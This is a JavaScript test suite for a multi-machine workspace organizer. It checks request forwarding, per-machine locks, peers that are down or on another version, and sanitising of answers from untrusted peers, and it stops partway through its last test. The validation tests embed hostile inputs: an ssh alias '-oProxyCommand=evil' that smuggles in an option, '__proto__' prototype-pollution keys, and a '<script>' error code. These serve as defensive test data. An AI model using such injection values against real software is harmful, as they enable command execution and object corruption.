'use strict';

// S4: the organizer across machines. A "mac" organizer forwards an action that names another machine to that machine's own organizer, over the loopback
// port a forward would open (here: a real second organizer server on an ephemeral port, or a stand-in that says what it likes). Nothing here reaches a real
// Herdr, a real home or another machine, and no file made here is a credential: the stand-in's session value exists only in memory.

const test = require('node:test');
const assert = require('node:assert/strict');
const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const path = require('path');
const { startServer, client, fakeRunner, request, tempTree } = require('./helpers');
const { createPeers, readLinks, fromEnvironment, API_VERSION } = require('../peers');
const boundary = require('../boundary');

const MAC = { id: 'mac', label: 'Mac', tier: 'private' };
const SIGMA = { id: 'sigma', label: 'sigma-1', tier: 'shared' };
const COMMIT_A = 'a'.repeat(40);
const COMMIT_B = 'b'.repeat(40);

const SNAPSHOT = {
  version: 1, generated_at: '2026-12-08T10:00:00.000Z', herdr_session: 'project-a',
  workspaces: [{ id: 'w1', label: 'Alpha space', focused: true, tab_count: 1, pane_count: 1, tabs: [{ id: 'w1:t1', label: 'alpha tab', index: 1, pane_count: 1, focused: true, agent_statuses: { idle: 1 } }] }],
  archives: [], batches: [],
};

// A tool folder with a live snapshot in it, for a server whose snapshot-data should answer.
function toolFolder(tree, name, snapshot = SNAPSHOT) {
  const dir = tree.mkdir(`${name}/state/workspace-organizer`);
  tree.write(`${name}/state/workspace-organizer/live-snapshot.json`, JSON.stringify(snapshot));
  tree.trackDir(`${name}/state/workspace-organizer`);
  tree.trackDir(`${name}/state`);
  tree.trackDir(name);
  return path.dirname(path.dirname(dir));
}

function cleanCache(tree, name) {
  tree.sweep(`${name}/state/workspace-organizer/peers/sigma`);
  for (const rel of ['peers/sigma', 'peers']) tree.trackDir(`${name}/state/workspace-organizer/${rel}`);
}

// A second organizer (the "sigma" machine) and a first one (the "mac") whose peers point at it.
async function pair({ sigmaRunner, sigmaTools, macRunner, links, commits = [COMMIT_A, COMMIT_B] } = {}) {
  const tree = tempTree('herdr-organizer-machines-');
  const sigmaPeers = createPeers({ self: SIGMA, commit: commits[1] });
  const sigma = await startServer({ runner: sigmaRunner, toolRoot: sigmaTools || toolFolder(tree, 'sigma-tools'), peers: sigmaPeers });
  const macTools = tree.mkdir('mac-tools');
  const peers = createPeers({ self: MAC, toolRoot: macTools, commit: commits[0], links: links || [{ id: 'sigma', label: 'sigma-1', tier: 'shared', ssh: 'sigma', organizer_port: sigma.port }] });
  const mac = await startServer({ runner: macRunner, peers, toolRoot: tree.abs('mac-tools') });
  return {
    tree, sigma, mac, peers, macTools,
    macClient: await client(mac),
    sigmaClient: await client(sigma),
    async close() {
      await mac.close();
      await sigma.close();
      cleanCache(tree, 'mac-tools');
      tree.cleanup();
    },
  };
}

// A stand-in for another machine's organizer: it hands out a session value, answers `hello` as the named machine and leaves every other action to `answer`.
async function standIn(answer, { hello } = {}) {
  const session = crypto.randomBytes(24).toString('hex');
  const seen = [];
  const server = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', (chunk) => chunks.push(chunk));
    req.on('end', () => {
      const text = Buffer.concat(chunks).toString('utf8');
      seen.push({ method: req.method, url: req.url, headers: req.headers, body: text });
      const reply = (status, value) => { res.writeHead(status, { 'content-type': 'application/json' }); res.end(typeof value === 'string' ? value : JSON.stringify(value)); };
      if (req.method === 'GET' && req.url === '/api/herdr-organizer/token') { reply(200, { status: 'ok', token: session, header: 'x-herdr-organizer-token' }); return; }
      const { action, params } = JSON.parse(text || '{}');
      if (action === 'hello') {
        const answered = hello ? hello() : { status: 'ok', action: 'hello', data: { machine: SIGMA, api_version: API_VERSION, commit: COMMIT_B, tool: 'herdr-organizer' } };
        reply(answered.http || 200, answered.body || answered);
        return;
      }
      answer({ action, params, req, res, reply, session });
    });
  });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  return { port: server.address().port, seen, session, close: () => new Promise((resolve) => { server.closeAllConnections(); server.close(resolve); }) };
}

async function macWith(standin, extra = {}) {
  const tree = tempTree('herdr-organizer-hostile-');
  const peers = createPeers({ self: MAC, toolRoot: tree.abs('mac-tools'), commit: COMMIT_A, links: [{ id: 'sigma', label: 'sigma-1', tier: 'shared', ssh: 'sigma', organizer_port: standin.port }], ...extra });
  const mac = await startServer({ peers, toolRoot: tree.abs('mac-tools') });
  return { mac, peers, tree, client: await client(mac), async close() { await mac.close(); cleanCache(tree, 'mac-tools'); tree.cleanup(); } };
}

const post = (c, action, params, machine) => request({
  port: c.port, method: 'POST', path: '/api/herdr-organizer/run',
  headers: { Host: 'localhost:' + c.port, Origin: 'http://localhost:' + c.port, 'Content-Type': 'application/json', 'X-Herdr-Organizer-Token': c.token },
  body: { action, ...(params === undefined ? {} : { params }), ...(machine === undefined ? {} : { machine }) },
});

// ---- the machines list ----

test('machines: this machine first, then each linked machine with whether it answers, and the page can read both ids', async () => {
  const env = await pair();
  try {
    const answer = await env.macClient.post('machines');
    assert.equal(answer.status, 200);
    const { self, machines } = answer.json.data;
    assert.deepEqual(self, MAC);
    assert.equal(machines.length, 2);
    assert.deepEqual({ id: machines[0].id, self: machines[0].self, status: machines[0].status }, { id: 'mac', self: true, status: 'up' });
    assert.deepEqual({ id: machines[1].id, label: machines[1].label, tier: machines[1].tier, ssh: machines[1].ssh, status: machines[1].status, self: machines[1].self }, { id: 'sigma', label: 'sigma-1', tier: 'shared', ssh: 'sigma', status: 'up', self: false });
    assert.equal(machines[1].commit, COMMIT_B);
    assert.equal(machines[1].local_commit, COMMIT_A);
  } finally { await env.close(); }
});

test('machines: a server with no links lists only itself, and hello says who it is', async () => {
  const server = await startServer();
  try {
    const { post: run } = await client(server);
    const list = (await run('machines')).json.data;
    assert.equal(list.machines.length, 1);
    assert.equal(list.machines[0].self, true);
    const hello = (await run('hello')).json.data;
    assert.equal(hello.api_version, API_VERSION);
    assert.equal(hello.tool, 'herdr-organizer');
  } finally { await server.close(); }
});

test('machines: a probe is not repeated within a few seconds, and fresh forces one', async () => {
  const stand = await standIn(() => {});
  const env = await macWith(stand);
  try {
    await env.client.post('machines');
    await env.client.post('machines');
    const hellos = () => stand.seen.filter((entry) => entry.method === 'POST' && JSON.parse(entry.body).action === 'hello').length;
    assert.equal(hellos(), 1);
    await env.client.post('machines', { fresh: true });
    assert.equal(hellos(), 2);
  } finally { await env.close(); await stand.close(); }
});

test('machines: an unknown or malformed machine is refused, and an action that answers for one machine only refuses another', async () => {
  const env = await pair();
  try {
    const c = { port: env.mac.port, token: env.macClient.token };
    assert.equal((await post(c, 'sessions', undefined, 'nowhere')).status, 404);
    assert.equal((await post(c, 'sessions', undefined, 'nowhere')).json.code, 'unknown_machine');
    for (const bad of ['../x', 'SIGMA', '', 'a'.repeat(40), 5]) assert.equal((await post(c, 'sessions', undefined, bad)).status, 400, String(bad));
    assert.equal((await post(c, 'machines', {}, 'sigma')).status, 400);
    assert.equal((await post(c, 'hello', undefined, 'sigma')).json.code, 'local_only');
    // this machine's own id means this machine
    assert.equal((await post(c, 'sessions', undefined, 'mac')).status, 200);
    // a server with no links knows no machine at all
    const alone = await startServer();
    try {
      const own = await client(alone);
      assert.equal((await post({ port: alone.port, token: own.token }, 'sessions', undefined, 'sigma')).json.code, 'unknown_machine');
    } finally { await alone.close(); }
  } finally { await env.close(); }
});

// ---- forwarding ----

test('a tier 0 action that names sigma runs on sigma, and only there', async () => {
  const sigmaRunner = fakeRunner({ sessions: [{ default: true, name: 'default', running: false }, { default: false, name: 'sigma-lab', running: true }] });
  const macRunner = fakeRunner();
  const env = await pair({ sigmaRunner: sigmaRunner.runner, macRunner: macRunner.runner });
  try {
    const c = { port: env.mac.port, token: env.macClient.token };
    const there = await post(c, 'sessions', undefined, 'sigma');
    assert.equal(there.status, 200);
    assert.equal(there.json.machine, 'sigma');
    assert.deepEqual(there.json.data.filter((item) => item.selectable).map((item) => item.name), ['sigma-lab']);
    const here = await post(c, 'sessions');
    assert.deepEqual(here.json.data.filter((item) => item.selectable).map((item) => item.name).sort(), ['project-a', 'project-b'].sort().filter((name) => here.json.data.some((item) => item.name === name && item.selectable)));
    assert.equal(sigmaRunner.calls.filter((call) => call.file === 'herdr').length > 0, true, 'sigma ran its own herdr');
    // the mac's own runner never saw the call that named sigma: its calls are the one local request above
    assert.equal(macRunner.calls.filter((call) => call.file === 'herdr' && call.args.includes('list')).length, 1);
  } finally { await env.close(); }
});

test('a tier 1 write that names sigma is run by sigma under its own confirm check, token and lock', async () => {
  const sigmaRunner = fakeRunner();
  const macRunner = fakeRunner();
  const env = await pair({ sigmaRunner: sigmaRunner.runner, macRunner: macRunner.runner });
  try {
    const c = { port: env.mac.port, token: env.macClient.token };
    // the owner re-validates: a wrong confirm is refused there, and its refusal comes back with its own code
    const refused = await post(c, 'verify-apply', { session: 'project-a', confirm: 'apply:project-b' }, 'sigma');
    assert.equal(refused.status, 400);
    assert.equal(refused.json.code, 'confirm_required');
    assert.equal(sigmaRunner.calls.filter((call) => call.args.includes('--apply')).length, 0);
    const ok = await post(c, 'verify-apply', { session: 'project-a', confirm: 'apply:project-a' }, 'sigma');
    assert.equal(ok.status, 200, ok.raw);
    assert.equal(ok.json.machine, 'sigma');
    assert.equal(ok.json.data.written, 1);
    assert.equal(sigmaRunner.calls.filter((call) => call.args.includes('--apply')).length, 1, 'sigma applied');
    assert.equal(macRunner.calls.filter((call) => call.args.includes('--apply')).length, 0, 'the mac did not');
    // a seal and a manual identity travel the same way
    const sealed = await post(c, 'seal-bundle', { sessions: ['project-a'], acknowledgements: { volatile: ['project-a|w1|w1:t1|w1:p1'], mixed: ['project-a|w2|w2:t1'] }, confirm: 'seal:project-a' }, 'sigma');
    assert.ok([200, 400, 502, 504].includes(sealed.status), sealed.raw);
    assert.equal(macRunner.calls.filter((call) => call.args.includes('prepare-restart-recovery')).length, 0, 'the mac never ran a seal for sigma');
    assert.ok(sigmaRunner.calls.filter((call) => call.args.includes('prepare-restart-recovery')).length > 0, 'sigma ran it');
  } finally { await env.close(); }
});

test('the request sigma receives is the one a browser at sigma would send: its own Host and Origin, a session it handed out, nothing of the mac\'s', async () => {
  const stand = await standIn(({ reply }) => reply(200, { status: 'ok', action: 'sessions', data: [] }));
  const env = await macWith(stand);
  try {
    const c = { port: env.mac.port, token: env.client.token };
    assert.equal((await post(c, 'sessions', undefined, 'sigma')).status, 200);
    const run = stand.seen.filter((entry) => entry.method === 'POST' && JSON.parse(entry.body).action === 'sessions')[0];
    assert.equal(run.headers.host, `localhost:${stand.port}`);
    assert.equal(run.headers.origin, `http://localhost:${stand.port}`);
    assert.equal(run.headers['content-type'], 'application/json');
    assert.equal(run.headers['x-herdr-organizer-token'], stand.session);
    assert.equal(run.headers['x-conn-forwarded-from'], 'mac');
    assert.notEqual(run.headers['x-herdr-organizer-token'], env.client.token, 'the mac\'s own session value is never sent');
    for (const name of Object.keys(run.headers)) assert.equal(/^(cookie|authorization|proxy-authorization|x-forwarded-for)$/i.test(name), false, name);
    assert.equal(JSON.stringify(JSON.parse(run.body)), JSON.stringify({ action: 'sessions' }), 'the body is the fixed action and its validated params, nothing else');
  } finally { await env.close(); await stand.close(); }
});

test('params are validated here before anything is sent: an unknown action or param never leaves', async () => {
  const stand = await standIn(({ reply }) => reply(200, { status: 'ok', data: {} }));
  const env = await macWith(stand);
  try {
    const c = { port: env.mac.port, token: env.client.token };
    assert.equal((await post(c, 'not-an-action', {}, 'sigma')).status, 400);
    assert.equal((await post(c, 'verify', { session: 'project-a', extra: 1 }, 'sigma')).status, 400);
    assert.equal((await post(c, 'verify', {}, 'sigma')).status, 400);
    assert.equal(stand.seen.filter((entry) => entry.method === 'POST').length, 0, 'not even a hello was sent for a request that was refused here');
  } finally { await env.close(); await stand.close(); }
});

test('one change at a time per machine: a second write to sigma waits out, a write to the mac does not', async () => {
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  const sigmaRunner = fakeRunner({ handle: async (file, args) => { if (args.includes('--apply')) await gate; return undefined; } });
  const env = await pair({ sigmaRunner: sigmaRunner.runner });
  try {
    const c = { port: env.mac.port, token: env.macClient.token };
    const first = post(c, 'verify-apply', { session: 'project-a', confirm: 'apply:project-a' }, 'sigma');
    await new Promise((resolve) => setTimeout(resolve, 150));
    const second = await post(c, 'verify-apply', { session: 'project-a', confirm: 'apply:project-a' }, 'sigma');
    assert.equal(second.status, 409);
    assert.equal(second.json.code, 'busy');
    const local = await post(c, 'verify-apply', { session: 'project-a', confirm: 'apply:project-a' });
    assert.equal(local.status, 200, 'the mac\'s own write is not blocked by a seal on sigma');
    release();
    assert.equal((await first).status, 200);
    assert.equal((await post(c, 'verify-apply', { session: 'project-a', confirm: 'apply:project-a' }, 'sigma')).status, 200, 'the lock is free again');
  } finally { release(); await env.close(); }
});

// ---- a machine that is down, and one that is not the same version ----

test('a machine that is down is refused with why, nothing is queued, and its last snapshot is still shown, marked', async () => {
  const env = await pair();
  try {
    const c = { port: env.mac.port, token: env.macClient.token };
    const live = await post(c, 'snapshot-data', undefined, 'sigma');
    assert.equal(live.status, 200);
    assert.equal(live.json.data.machine.stale, false);
    assert.equal(live.json.data.machine.id, 'sigma');
    assert.equal(live.json.data.workspaces[0].label, 'Alpha space');
    assert.match(live.json.data.organizer_command, /^python3 /);
    await env.sigma.close();
    env.sigma.closed = true;
    const stale = await post(c, 'snapshot-data', undefined, 'sigma');
    assert.equal(stale.status, 200);
    assert.equal(stale.json.data.machine.stale, true);
    assert.match(stale.json.data.machine.as_of, /^\d{4}-\d\d-\d\dT/);
    assert.match(stale.json.data.machine.since, /^\d{4}-\d\d-\d\dT/);
    assert.equal(stale.json.data.workspaces[0].label, 'Alpha space', 'the last snapshot, not an empty one');
    for (const [action, params] of [['sessions'], ['verify', { session: 'project-a' }], ['verify-apply', { session: 'project-a', confirm: 'apply:project-a' }]]) {
      const refused = await post(c, action, params, 'sigma');
      assert.equal(refused.status, 503, action);
      assert.equal(refused.json.code, 'machine_down', action);
      assert.match(refused.json.message, /sigma-1 is not reachable\. Nothing was sent to it\./);
      assert.equal(refused.json.details.machine, 'sigma');
      assert.match(refused.json.details.since, /^\d{4}-/);
    }
    const list = (await env.macClient.post('machines', { fresh: true })).json.data.machines;
    assert.equal(list[1].status, 'down');
    assert.match(list[1].reason, /forward|answers|reach/i);
    assert.equal((await post(c, 'sessions')).status, 200, 'the mac itself is untouched');
  } finally {
    // the sigma server is already closed; only the mac and the folders are left
    await env.mac.close();
    cleanCache(env.tree, 'mac-tools');
    env.tree.cleanup();
  }
});

test('the last snapshot also survives a restart of the mac organizer (it is kept in an owner-only folder)', async () => {
  const env = await pair();
  try {
    const c = { port: env.mac.port, token: env.macClient.token };
    assert.equal((await post(c, 'snapshot-data', undefined, 'sigma')).status, 200);
    const file = path.join(env.macTools, 'state', 'workspace-organizer', 'peers', 'sigma', 'snapshot.json');
    assert.equal(fs.statSync(file).mode & 0o777, 0o600);
    assert.equal(fs.statSync(path.dirname(file)).mode & 0o777, 0o700);
    const again = createPeers({ self: MAC, toolRoot: env.macTools, commit: COMMIT_A, links: [{ id: 'sigma', label: 'sigma-1', tier: 'shared', ssh: 'sigma', organizer_port: 1 }] });
    const kept = again.get('sigma').snapshot();
    assert.equal(kept.data.workspaces[0].label, 'Alpha space');
    assert.match(kept.as_of, /^\d{4}-/);
  } finally { await env.close(); }
});

test('a machine whose organizer speaks another API version is "needs update": both commits are named and nothing is forwarded', async () => {
  const stand = await standIn(({ reply }) => reply(200, { status: 'ok', data: [] }), { hello: () => ({ status: 'ok', action: 'hello', data: { machine: SIGMA, api_version: API_VERSION + 1, commit: COMMIT_B, tool: 'herdr-organizer' } }) });
  const env = await macWith(stand);
  try {
    const list = (await env.client.post('machines')).json.data.machines;
    assert.equal(list[1].status, 'needs_update');
    assert.match(list[1].reason, new RegExp(COMMIT_B.slice(0, 12)));
    assert.match(list[1].reason, new RegExp(COMMIT_A.slice(0, 12)));
    const c = { port: env.mac.port, token: env.client.token };
    const refused = await post(c, 'sessions', undefined, 'sigma');
    assert.equal(refused.status, 503);
    assert.equal(refused.json.code, 'machine_needs_update');
    assert.equal(stand.seen.filter((entry) => entry.method === 'POST' && JSON.parse(entry.body).action !== 'hello').length, 0, 'only the hello was sent');
  } finally { await env.close(); await stand.close(); }
});

test('a node from before machines existed (it does not know hello) is "needs update", not half-working', async () => {
  const stand = await standIn(() => {}, { hello: () => ({ http: 400, body: { status: 'error', code: 'unknown_action', message: 'Unknown action.' } }) });
  const env = await macWith(stand);
  try {
    const list = (await env.client.post('machines')).json.data.machines;
    assert.equal(list[1].status, 'needs_update');
    assert.match(list[1].reason, /deploy\.sh apply/);
  } finally { await env.close(); await stand.close(); }
});

test('a node that says it is another machine than the one linked is never shown', async () => {
  const stand = await standIn(() => {}, { hello: () => ({ status: 'ok', action: 'hello', data: { machine: { id: 'other', label: 'Other', tier: 'private' }, api_version: API_VERSION, commit: null, tool: 'herdr-organizer' } }) });
  const env = await macWith(stand);
  try {
    const list = (await env.client.post('machines')).json.data.machines;
    assert.equal(list[1].status, 'down');
    assert.match(list[1].reason, /says it is "other", not "sigma"/);
    const refused = await post({ port: env.mac.port, token: env.client.token }, 'sessions', undefined, 'sigma');
    assert.equal(refused.status, 503);
  } finally { await env.close(); await stand.close(); }
});

test('a write whose answer is lost is reported as unconfirmed, a read as not reachable, and neither is retried', async () => {
  let writes = 0;
  const stand = await standIn(({ action, req }) => { if (action === 'verify-apply') writes += 1; req.socket.destroy(); });
  const env = await macWith(stand);
  try {
    const c = { port: env.mac.port, token: env.client.token };
    const write = await post(c, 'verify-apply', { session: 'project-a', confirm: 'apply:project-a' }, 'sigma');
    assert.equal(write.status, 504);
    assert.equal(write.json.code, 'unconfirmed');
    assert.match(write.json.message, /may or may not have been made/);
    assert.equal(writes, 1, 'sent once');
    const read = await post(c, 'sessions', undefined, 'sigma');
    assert.equal(read.status, 503);
    assert.equal(read.json.code, 'machine_down');
  } finally { await env.close(); await stand.close(); }
});

test('a restarted organizer has a new session value: the refused request is asked once more with the new one', async () => {
  let current = crypto.randomBytes(24).toString('hex');
  const seen = [];
  const server = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', (chunk) => chunks.push(chunk));
    req.on('end', () => {
      const text = Buffer.concat(chunks).toString('utf8');
      const reply = (status, value) => { res.writeHead(status, { 'content-type': 'application/json' }); res.end(JSON.stringify(value)); };
      if (req.method === 'GET') { reply(200, { status: 'ok', token: current, header: 'x-herdr-organizer-token' }); return; }
      if (req.headers['x-herdr-organizer-token'] !== current) { seen.push('refused'); reply(403, { status: 'error', code: 'refused', message: 'Missing or invalid token' }); return; }
      const { action } = JSON.parse(text);
      seen.push(action);
      if (action === 'hello') reply(200, { status: 'ok', data: { machine: SIGMA, api_version: API_VERSION, commit: null, tool: 'herdr-organizer' } });
      else reply(200, { status: 'ok', action, data: [] });
    });
  });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const tree = tempTree('herdr-organizer-rotate-');
  const peers = createPeers({ self: MAC, toolRoot: tree.abs('t'), links: [{ id: 'sigma', label: 'sigma-1', tier: 'shared', ssh: 'sigma', organizer_port: server.address().port }] });
  const mac = await startServer({ peers });
  try {
    const own = await client(mac);
    const c = { port: mac.port, token: own.token };
    assert.equal((await post(c, 'sessions', undefined, 'sigma')).status, 200);
    current = crypto.randomBytes(24).toString('hex');
    assert.equal((await post(c, 'sessions', undefined, 'sigma')).status, 200);
    assert.deepEqual(seen, ['hello', 'sessions', 'refused', 'sessions']);
  } finally { await mac.close(); server.closeAllConnections(); await new Promise((resolve) => server.close(resolve)); tree.cleanup(); }
});

// ---- the boundary: what a machine nobody on this side controls may say ----

test('hostile answers: a wrong shape, a wrong type, a poisoned key, a deep or huge or non-JSON body is refused or cleaned, never passed on', async () => {
  const answers = {
    sessions: (reply) => reply(200, { status: 'ok', action: 'sessions', data: { not: 'a list' } }),
    bundles: (reply) => reply(200, { status: 'ok', action: 'bundles', data: { generated_at: 5, boot_time: 'x', bundles: [] } }),
    verify: (reply) => reply(200, '{"status":"ok","action":"verify","data":{"session":"project-a","generated_at":"t","rows":[],"summary":{},"__proto__":{"polluted":"yes"},"extra":"dropped"}}'),
    preflight: (reply) => reply(200, { status: 'ok', action: 'preflight', data: JSON.parse('{"sessions":[],"ready_to_seal":true,"acknowledged":{},"generated_at":"t","failures":[' + '['.repeat(40) + ']'.repeat(40) + ']}') }),
    'share-report': (reply) => reply(200, { status: 'ok', action: 'share-report', data: { markdown: 'x'.repeat(300 * 1024), filename: 'herdr-restart-readiness-20261208T100000Z.md', labels_included: false, excluded: [], leak_scan: 'ok' } }),
    'leader-space': (reply) => reply(200, 'this is not json'),
  };
  const stand = await standIn(({ action, reply }) => (answers[action] || ((r) => r(200, { status: 'ok', data: {} })))(reply));
  const env = await macWith(stand);
  try {
    const c = { port: env.mac.port, token: env.client.token };
    for (const action of ['sessions', 'bundles', 'preflight', 'share-report']) {
      const params = action === 'preflight' ? { sessions: ['project-a'] } : action === 'share-report' ? { sessions: ['project-a'] } : undefined;
      const refused = await post(c, action, params, 'sigma');
      assert.equal(refused.status, 502, action);
      assert.equal(refused.json.code, 'peer_invalid', action);
    }
    const cleaned = await post(c, 'verify', { session: 'project-a' }, 'sigma');
    assert.equal(cleaned.status, 200, cleaned.raw);
    assert.deepEqual(Object.keys(cleaned.json.data).sort(), ['generated_at', 'rows', 'session', 'summary']);
    assert.equal(cleaned.json.dropped, 1, 'the one field nobody asked for was counted');
    assert.equal({}.polluted, undefined, 'no prototype was polluted');
    const garbled = await post(c, 'leader-space', undefined, 'sigma');
    assert.equal(garbled.status, 502);
  } finally { await env.close(); await stand.close(); }
});

test('an error answer from a machine keeps only a short code, message and details', async () => {
  const stand = await standIn(({ reply }) => reply(409, { status: 'error', code: 'Busy<script>', message: 'x\u0000y\n' + 'z'.repeat(1000), details: { fine: 1 }, secret: 'dropped', stack: 'dropped' }));
  const env = await macWith(stand);
  try {
    const refused = await post({ port: env.mac.port, token: env.client.token }, 'verify', { session: 'project-a' }, 'sigma');
    assert.equal(refused.status, 409);
    assert.equal(refused.json.code, 'machine_error', 'a code that is not a plain word is replaced');
    assert.ok(refused.json.message.length <= 400);
    assert.equal(/[\u0000-\u001f]/.test(refused.json.message), false);
    assert.deepEqual(refused.json.details, { fine: 1 });
    assert.equal(refused.raw.includes('dropped'), false);
  } finally { await env.close(); await stand.close(); }
});

test('the boundary: clean() copies plain data only and drops poisoned keys', () => {
  const value = JSON.parse('{"a":1,"__proto__":{"x":1},"constructor":{"y":2},"nested":{"prototype":3,"ok":[1,"two",null,true]}}');
  const copy = boundary.clean(value);
  assert.deepEqual(copy, { a: 1, nested: { ok: [1, 'two', null, true] } });
  assert.equal(Object.getPrototypeOf(copy), Object.prototype);
  assert.throws(() => boundary.clean('x'.repeat(300 * 1024)), boundary.BoundaryError);
  assert.throws(() => boundary.clean(new Array(10001).fill(1)), boundary.BoundaryError);
  assert.throws(() => boundary.clean(JSON.parse('['.repeat(30) + ']'.repeat(30))), boundary.BoundaryError);
  assert.throws(() => boundary.parseAnswer('x'.repeat(boundary.MAX_BYTES + 1)), boundary.BoundaryError);
});

test('the boundary shapes cover every field the real adapter answers with, so they cannot drift apart unnoticed', async () => {
  const server = await startServer({ toolRoot: undefined });
  const tree = tempTree('herdr-organizer-shapes-');
  const tools = toolFolder(tree, 'tools');
  const own = await startServer({ toolRoot: tools });
  try {
    const { post: run } = await client(own);
    const probes = [
      ['sessions'], ['snapshot-data'], ['bundles'], ['archive-context', { prefixes: [] }], ['rollover-state'], ['leader-space'], ['cleanup-preview', { session: 'project-a' }],
      ['archive-all-preview', { session: 'project-a' }], ['verify', { session: 'project-a' }], ['preflight', { sessions: ['project-a'] }], ['share-report', { sessions: ['project-a'] }],
      ['verify-apply', { session: 'project-a', confirm: 'apply:project-a' }],
    ];
    for (const [action, params] of probes) {
      const answer = await run(action, params);
      assert.equal(answer.status, 200, `${action}: ${answer.raw.slice(0, 200)}`);
      const shaped = boundary.shapeData(action, answer.json.data);
      assert.equal(shaped.dropped, 0, `${action} answers a field boundary.js does not list`);
    }
    // every action that can be forwarded has a shape; the ones that answer for this machine only are named here, each with why, and nothing else is exempt
    const THIS_MACHINE_ONLY = {
      hello: 'peers.js asks it of the far machine itself',
      machines: 'the list of machines is this server\'s own',
      'account-switch-accounts': 'this-machine-only, refused before any dial',
      'account-switch-command': 'this-machine-only, refused before any dial',
      'account-switch-preview': 'this-machine-only, refused before any dial',
      'account-switch-run': 'this-machine-only, refused before any dial',
      'account-switch-status': 'this-machine-only, refused before any dial',
    };
    assert.deepEqual(Object.entries(own.api.ACTIONS).filter(([, spec]) => spec.local).map(([name]) => name).sort(), Object.keys(THIS_MACHINE_ONLY).sort(), 'an action is marked this-machine-only on purpose, here and in api.js');
    for (const name of Object.keys(own.api.ACTIONS)) if (!Object.hasOwn(THIS_MACHINE_ONLY, name)) assert.ok(Object.hasOwn(boundary.SHAPES, name), `${name} has a boundary shape`);
  } finally { await own.close(); await server.close(); tree.cleanup(); }
});

// ---- the links file and the machine it says ----

test('links: a file that is missing is no links; a bad entry is skipped with its reason and the rest are kept', () => {
  const tree = tempTree('herdr-organizer-links-');
  try {
    assert.deepEqual(readLinks({ file: tree.abs('none.json') }), { links: [], problems: [], file: tree.abs('none.json') });
    const file = tree.write('links.json', JSON.stringify({ links: [
      { id: 'sigma', label: 'sigma-1', tier: 'shared', ssh: 'sigma', organizer_port: 18767 },
      { id: 'mbp', tier: 'private', organizer_port: 18768 },
      { id: 'Bad', tier: 'shared', organizer_port: 18769 },
      { id: 'x1', tier: 'sideways', organizer_port: 18769 },
      { id: 'x2', tier: 'shared', ssh: '-oProxyCommand=evil', organizer_port: 18769 },
      { id: 'x4', tier: 'shared', organizer_port: 80 },
      { id: 'sigma', tier: 'shared', organizer_port: 18769 },
      { id: 'me', tier: 'private', organizer_port: 18769 },
    ] }));
    const read = readLinks({ file, selfId: 'me' });
    assert.deepEqual(read.links.map((link) => link.id), ['sigma', 'mbp']);
    assert.deepEqual(read.links[1], { id: 'mbp', label: 'mbp', tier: 'private', ssh: 'mbp', organizer_port: 18768 }, 'the ssh alias defaults to the id; the port is the entry\'s own');
    assert.equal(read.problems.length, 6);
    assert.match(read.problems.join('\n'), /not a plain alias/);
    assert.match(read.problems.join('\n'), /names this machine itself/);
    // an id that is reserved, an entry that is no object, and a list longer than eight links
    const odd = readLinks({ file: tree.write('odd.json', JSON.stringify({ links: [{ id: 'local', tier: 'private', organizer_port: 18767 }, 'nope', ...Array.from({ length: 9 }, (_, i) => ({ id: 'm' + i, tier: 'private', organizer_port: 18767 + i }))] })) });
    assert.equal(odd.links.length, 6, 'eight entries are read, two of them refused');
    assert.match(odd.problems.join('\n'), /more than 8 links/);
    const broken = tree.write('broken.json', '{');
    assert.match(readLinks({ file: broken }).problems[0], /not valid JSON/);
    assert.match(readLinks({ file: tree.write('shape.json', '{"links":5}') }).problems[0], /no "links" list/);
  } finally { tree.cleanup(); }
});

test('links: an entry that is not for this organizer is skipped with no problem and no count; one that carries an organizer_port is still held to every rule', () => {
  const tree = tempTree('herdr-organizer-links-shared-file-');
  try {
    const readerLink = { id: 'sigma', tier: 'shared', ssh: 'sigma', dest: '~/workspace/conn' };
    const socketLab = { id: 'labsock', tier: 'shared', socket: '/x' };
    const connEntry = { id: 'conn2', herdr: { session: 'work', bin: 'herdr', far_socket: '/y' } };
    const connEntryWithPort = { id: 'conn3', tier: 'shared', herdr: { session: 'work' }, organizer_port: 18770 };
    const organizerLink = { id: 'boxy', tier: 'shared', ssh: 'boxy', organizer_port: 18771 };
    const alias = { id: 'owner', tier: 'shared', ssh: 'owner@boxy', organizer_port: 18772 };
    const read = (links) => readLinks({ file: tree.write('shared.json', JSON.stringify({ links })) });
    const quiet = read([readerLink, socketLab, connEntry, connEntryWithPort]);
    assert.deepEqual(quiet, { links: [], problems: [], file: tree.abs('shared.json') }, 'the reader\'s link, a socket-only lab link and Conn\'s entries are not machines of this organizer, and nothing is said about them');
    const mixed = read([readerLink, socketLab, connEntry, organizerLink, alias]);
    assert.deepEqual(mixed.links.map((link) => link.id), ['boxy'], 'only the entry that names an organizer_port counts');
    assert.equal(mixed.problems.length, 1);
    assert.match(mixed.problems[0], /^link 5 \(owner\) has an "ssh" that is not a plain alias$/, 'an entry for this organizer that is malformed is still refused, under its place in the file');
    const many = read([...Array.from({ length: 12 }, (_, i) => ({ id: 'r' + i, tier: 'shared', ssh: 'r' + i })), organizerLink]);
    assert.deepEqual(many.links.map((link) => link.id), ['boxy'], 'entries for other readers do not count against the limit of eight');
    assert.deepEqual(many.problems, []);
    const noPort = read([{ id: 'p1', tier: 'shared', ssh: 'p1', organizer_port: null }, { id: 'p2', tier: 'shared', ssh: 'p2', organizer_port: '18767' }]);
    assert.deepEqual(noPort.links, []);
    assert.equal(noPort.problems.length, 2, 'a port that is there and is not a number is refused, not skipped');
    const file = tree.write('others-only.json', JSON.stringify({ links: [readerLink, socketLab, connEntry] }));
    const peers = fromEnvironment({ root: tree.abs('x'), env: { CONN_MACHINE_FILE: tree.write('mac.json', JSON.stringify({ id: 'mac', tier: 'private' })), CONN_LINKS_FILE: file }, home: tree.abs('home') });
    assert.deepEqual(peers.ids(), [], 'the organizer offers no machine for a file that holds only the entries of other readers');
    assert.deepEqual(peers.problems, [], 'and shows no "Machine links" warning for it');
  } finally { tree.cleanup(); }
});

test('a shared machine reaches no other machine: its links file is ignored, and it says so', () => {
  const tree = tempTree('herdr-organizer-shared-');
  try {
    const machineFile = tree.write('machine.json', JSON.stringify({ id: 'sigma', label: 'sigma-1', tier: 'shared' }));
    const linksFile = tree.write('links.json', JSON.stringify({ links: [{ id: 'mac', tier: 'private', organizer_port: 18767 }] }));
